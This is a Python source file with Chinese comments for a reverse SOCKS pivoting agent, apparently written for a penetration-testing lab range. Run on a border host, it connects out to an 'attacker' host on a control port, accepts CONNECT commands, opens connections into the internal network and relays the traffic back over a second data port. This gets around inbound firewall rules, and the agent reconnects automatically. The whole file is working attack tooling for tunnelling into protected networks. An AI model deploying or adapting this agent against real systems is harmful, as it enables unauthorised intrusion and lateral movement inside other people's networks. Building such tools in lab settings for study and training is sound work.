#!/usr/bin/env python3
"""L3 反向 SOCKS —— 边界机侧 agent（Python 标准库实现）。

原理
- 常规 SOCKS：攻击机主动连边界机的 1080 端口，边界机再代连内网。
  但如果边界机的入站端口被防火墙挡住，这条路就不通。
- 反向 SOCKS：由边界机主动外连攻击机的 9001 控制端口。
  攻击机想访问内网时，把目标地址通过控制通道发过来，
  边界机在自己的网络里连目标，再用一条新的 9002 数据连接把流量送回去。

两个通道
- 9001 控制通道：长期保持，传 CONNECT / OK / ERR 文本指令。
- 9002 数据通道：每个会话一条，首行写 sid，之后裸转发字节。
"""

import socket
import threading
import time

ATTACKER = "attacker"
CTRL_PORT = 9001
DATA_PORT = 9002

send_lock = threading.Lock()


def recv_line(sock):
    """按行读取，返回不含换行的字符串；对端关闭时返回 None。"""
    buf = b""
    while b"\n" not in buf:
        chunk = sock.recv(1)
        if not chunk:
            return None
        buf += chunk
    return buf.decode(errors="replace").strip()


def pipe(a, b):
    """双向转发两个 socket 的字节，直到任一方关闭。"""
    def copy(src, dst):
        try:
            while True:
                data = src.recv(65536)
                if not data:
                    break
                dst.sendall(data)
        except OSError:
            pass
        try:
            dst.shutdown(socket.SHUT_WR)
        except OSError:
            pass

    t = threading.Thread(target=copy, args=(a, b), daemon=True)
    t.start()
    copy(b, a)
    t.join(timeout=2)
    a.close()
    b.close()


def handle_connect(ctrl, sid, host, port):
    """为一次 CONNECT 请求建立目标连接 + 数据连接，然后转发。"""
    try:
        target = socket.create_connection((host, port), timeout=5)
    except OSError as exc:
        with send_lock:
            ctrl.sendall(f"ERR {sid} {exc}\n".encode())
        return

    try:
        data = socket.create_connection((ATTACKER, DATA_PORT), timeout=5)
        data.sendall(f"{sid}\n".encode())
    except OSError as exc:
        target.close()
        with send_lock:
            ctrl.sendall(f"ERR {sid} {exc}\n".encode())
        return

    with send_lock:
        ctrl.sendall(f"OK {sid}\n".encode())
    print(f"[agent] {sid} -> {host}:{port} established", flush=True)
    pipe(target, data)


def control_loop(ctrl):
    """读控制通道上的 CONNECT 指令。"""
    while True:
        line = recv_line(ctrl)
        if line is None:
            print("[agent] control channel closed", flush=True)
            break
        parts = line.split()
        if len(parts) != 4 or parts[0] != "CONNECT":
            continue
        _, sid, host, port = parts
        threading.Thread(
            target=handle_connect, args=(ctrl, sid, host, int(port)), daemon=True
        ).start()


def main():
    """保持长连接；控制通道断开后自动重连。

    为什么需要重连：attacker 容器一旦重建（改配置、重启靶场），
    旧的 TCP 连接就断了。第一版 agent 只在启动时连一次，断线后
    永远失联，L3/L8 全部失效——这是真实的健壮性坑。
    """
    while True:
        try:
            ctrl = socket.create_connection((ATTACKER, CTRL_PORT), timeout=3)
        except OSError:
            time.sleep(1)
            continue
        # 连接阶段用 3 秒超时避免死等；连上后必须清掉，否则控制通道
        # 空闲 3 秒就会被 recv 超时中断（这是另一个坑）。
        ctrl.settimeout(None)
        print(f"[agent] connected to {ATTACKER}:{CTRL_PORT}", flush=True)
        control_loop(ctrl)
        print("[agent] control channel lost, reconnecting...", flush=True)
        time.sleep(1)


if __name__ == "__main__":
    main()
